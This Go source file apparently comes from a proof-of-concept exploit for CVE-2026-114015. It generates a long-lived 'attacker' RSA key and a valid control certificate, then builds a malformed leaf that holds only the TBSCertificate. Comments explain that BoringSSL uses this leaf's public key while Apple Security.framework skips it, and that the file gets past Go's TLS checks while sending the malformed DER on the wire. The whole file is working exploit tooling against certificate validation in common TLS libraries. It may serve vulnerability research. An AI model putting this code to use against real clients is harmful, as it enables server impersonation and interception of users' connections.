package certchain

import (
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/asn1"
	"encoding/pem"
	"errors"
	"fmt"
	"math/big"
	"os"
	"path/filepath"
	"sync"
	"time"
)

const AttackerCommonName = "CVE-2026-114015 attacker"

// Identity is the long-lived attacker key and malformed leaf used for
// CVE-2026-114015. The malformed leaf contains only the TBSCertificate inside
// the outer SEQUENCE, so BoringSSL can use its public key while Apple
// Security.framework rejects the leaf and skips it.
//
// ControlLeaf is a normal, parseable certificate for the same key. Go's
// crypto/tls uses tls.Certificate.Leaf during certificate selection and
// signature-scheme checks, while sending tls.Certificate.Certificate verbatim
// on the wire. Keeping ControlLeaf separate lets us pass Go's checks and still
// send the malformed DER as the first certificate.
type Identity struct {
	Key              *rsa.PrivateKey
	MalformedLeafDER []byte
	ControlLeafDER   []byte
	ControlLeaf      *x509.Certificate
}

var identityMu sync.Mutex

func LoadOrCreate(dataDir string) (*Identity, error) {
	identityMu.Lock()
	defer identityMu.Unlock()

	keyPath := filepath.Join(dataDir, "attacker-key.pem")
	leafPath := filepath.Join(dataDir, "attacker-leaf.der")
	controlPath := filepath.Join(dataDir, "attacker-control.der")
	if identity, err := loadIdentity(keyPath, leafPath, controlPath); err == nil {
		return identity, nil
	}
	identity, err := GenerateIdentity()
	if err != nil {
		return nil, err
	}
	if err := os.MkdirAll(dataDir, 0o700); err != nil {
		return nil, err
	}
	keyDER, err := x509.MarshalPKCS8PrivateKey(identity.Key)
	if err != nil {
		return nil, err
	}
	if err := atomicWrite(keyPath, pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: keyDER}), 0o600); err != nil {
		return nil, err
	}
	if err := atomicWrite(leafPath, identity.MalformedLeafDER, 0o600); err != nil {
		return nil, err
	}
	if err := atomicWrite(controlPath, identity.ControlLeafDER, 0o600); err != nil {
		return nil, err
	}
	return identity, nil
}

func GenerateIdentity() (*Identity, error) {
	key, err := rsa.GenerateKey(rand.Reader, 2048)
	if err != nil {
		return nil, err
	}
	controlDER, controlLeaf, err := generateControlCertificate(key)
	if err != nil {
		return nil, err
	}
	malformed, err := malformedLeaf(controlDER)
	if err != nil {
		return nil, err
	}
	if _, err := x509.ParseCertificate(malformed); err == nil {
		return nil, errors.New("malformed leaf unexpectedly parses as a full certificate")
	}
	if err := malformedLeafMatchesKey(malformed, key); err != nil {
		return nil, err
	}
	return &Identity{
		Key:              key,
		MalformedLeafDER: malformed,
		ControlLeafDER:   controlDER,
		ControlLeaf:      controlLeaf,
	}, nil
}

func generateControlCertificate(key *rsa.PrivateKey) ([]byte, *x509.Certificate, error) {
	serialLimit := new(big.Int).Lsh(big.NewInt(1), 128)
	serial, err := rand.Int(rand.Reader, serialLimit)
	if err != nil {
		return nil, nil, err
	}
	if serial.Sign() <= 0 {
		serial = big.NewInt(1)
	}
	now := time.Now()
	template := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: AttackerCommonName},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.Add(3650 * 24 * time.Hour),
		KeyUsage:              x509.KeyUsageDigitalSignature | x509.KeyUsageKeyEncipherment,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	der, err := x509.CreateCertificate(rand.Reader, template, template, &key.PublicKey, key)
	if err != nil {
		return nil, nil, err
	}
	leaf, err := x509.ParseCertificate(der)
	if err != nil {
		return nil, nil, fmt.Errorf("control certificate does not parse: %w", err)
	}
	if err := certificateMatchesKey(leaf, key); err != nil {
		return nil, nil, err
	}
	return der, leaf, nil
}

func loadIdentity(keyPath, leafPath, controlPath string) (*Identity, error) {
	keyPEM, err := os.ReadFile(keyPath)
	if err != nil {
		return nil, err
	}
	leafDER, err := os.ReadFile(leafPath)
	if err != nil {
		return nil, err
	}
	block, _ := pem.Decode(keyPEM)
	if block == nil {
		return nil, errors.New("invalid attacker key PEM")
	}
	keyAny, err := x509.ParsePKCS8PrivateKey(block.Bytes)
	if err != nil {
		return nil, err
	}
	key, ok := keyAny.(*rsa.PrivateKey)
	if !ok {
		return nil, errors.New("attacker key is not RSA")
	}
	if err := key.Validate(); err != nil {
		return nil, fmt.Errorf("invalid attacker key: %w", err)
	}
	if _, err := x509.ParseCertificate(leafDER); err == nil {
		return nil, errors.New("stored malformed leaf is a valid certificate")
	}
	if err := malformedLeafMatchesKey(leafDER, key); err != nil {
		return nil, err
	}

	controlDER, err := os.ReadFile(controlPath)
	var controlLeaf *x509.Certificate
	switch {
	case err == nil:
		controlLeaf, err = x509.ParseCertificate(controlDER)
		if err != nil {
			return nil, fmt.Errorf("parse stored control certificate: %w", err)
		}
		if err := certificateMatchesKey(controlLeaf, key); err != nil {
			return nil, err
		}
	case errors.Is(err, os.ErrNotExist):
		// Upgrade data directories created before ControlLeaf was introduced.
		controlDER, controlLeaf, err = generateControlCertificate(key)
		if err != nil {
			return nil, err
		}
		if err := atomicWrite(controlPath, controlDER, 0o600); err != nil {
			return nil, err
		}
	default:
		return nil, err
	}

	return &Identity{
		Key:              key,
		MalformedLeafDER: leafDER,
		ControlLeafDER:   controlDER,
		ControlLeaf:      controlLeaf,
	}, nil
}

func malformedLeafMatchesKey(leafDER []byte, key *rsa.PrivateKey) error {
	spki, err := extractSPKI(leafDER)
	if err != nil {
		return err
	}
	pub, err := x509.ParsePKIXPublicKey(spki)
	if err != nil {
		return err
	}
	rsaPub, ok := pub.(*rsa.PublicKey)
	if !ok || !rsaPub.Equal(&key.PublicKey) {
		return errors.New("malformed leaf SPKI does not match attacker key")
	}
	return nil
}

func certificateMatchesKey(cert *x509.Certificate, key *rsa.PrivateKey) error {
	rsaPub, ok := cert.PublicKey.(*rsa.PublicKey)
	if !ok || !rsaPub.Equal(&key.PublicKey) {
		return errors.New("control certificate public key does not match attacker key")
	}
	return nil
}

func malformedLeaf(certDER []byte) ([]byte, error) {
	var outer asn1.RawValue
	rest, err := asn1.Unmarshal(certDER, &outer)
	if err != nil {
		return nil, err
	}
	if len(rest) != 0 || outer.Class != asn1.ClassUniversal || outer.Tag != asn1.TagSequence || !outer.IsCompound {
		return nil, errors.New("unexpected certificate DER")
	}
	var tbs asn1.RawValue
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	if tbs.Class != asn1.ClassUniversal || tbs.Tag != asn1.TagSequence || !tbs.IsCompound {
		return nil, errors.New("first certificate field is not TBSCertificate")
	}
	out := make([]byte, 0, 1+5+len(tbs.FullBytes))
	out = append(out, 0x30)
	out = append(out, derLength(len(tbs.FullBytes))...)
	out = append(out, tbs.FullBytes...)
	return out, nil
}

func derLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var raw []byte
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x)}, raw...)
	}
	return append([]byte{byte(0x80 | len(raw))}, raw...)
}

func extractSPKI(certDER []byte) ([]byte, error) {
	var outer asn1.RawValue
	if _, err := asn1.Unmarshal(certDER, &outer); err != nil {
		return nil, err
	}
	if outer.Class != asn1.ClassUniversal || outer.Tag != asn1.TagSequence || !outer.IsCompound {
		return nil, errors.New("certificate is not a SEQUENCE")
	}
	var tbs asn1.RawValue
	if _, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil {
		return nil, err
	}
	if tbs.Class != asn1.ClassUniversal || tbs.Tag != asn1.TagSequence || !tbs.IsCompound {
		return nil, errors.New("TBSCertificate is not a SEQUENCE")
	}
	var fields [][]byte
	rest := tbs.Bytes
	for len(rest) > 0 {
		var field asn1.RawValue
		if _, err := asn1.Unmarshal(rest, &field); err != nil {
			return nil, err
		}
		fields = append(fields, field.FullBytes)
		rest = rest[len(field.FullBytes):]
	}
	idx := 0
	if len(fields) > 0 && len(fields[0]) > 0 && fields[0][0] == 0xa0 {
		idx = 1
	}
	if len(fields) < idx+6 {
		return nil, errors.New("TBSCertificate has too few fields")
	}
	return fields[idx+5], nil
}

func atomicWrite(path string, data []byte, mode os.FileMode) error {
	dir := filepath.Dir(path)
	tmp, err := os.CreateTemp(dir, "."+filepath.Base(path)+"-*.tmp")
	if err != nil {
		return err
	}
	tmpName := tmp.Name()
	defer os.Remove(tmpName)
	if err := tmp.Chmod(mode); err != nil {
		_ = tmp.Close()
		return err
	}
	if _, err := tmp.Write(data); err != nil {
		_ = tmp.Close()
		return err
	}
	if err := tmp.Sync(); err != nil {
		_ = tmp.Close()
		return err
	}
	if err := tmp.Close(); err != nil {
		return err
	}
	if err := os.Rename(tmpName, path); err == nil {
		return nil
	}
	// Windows does not replace an existing destination with Rename.
	if err := os.Remove(path); err != nil && !errors.Is(err, os.ErrNotExist) {
		return err
	}
	return os.Rename(tmpName, path)
}
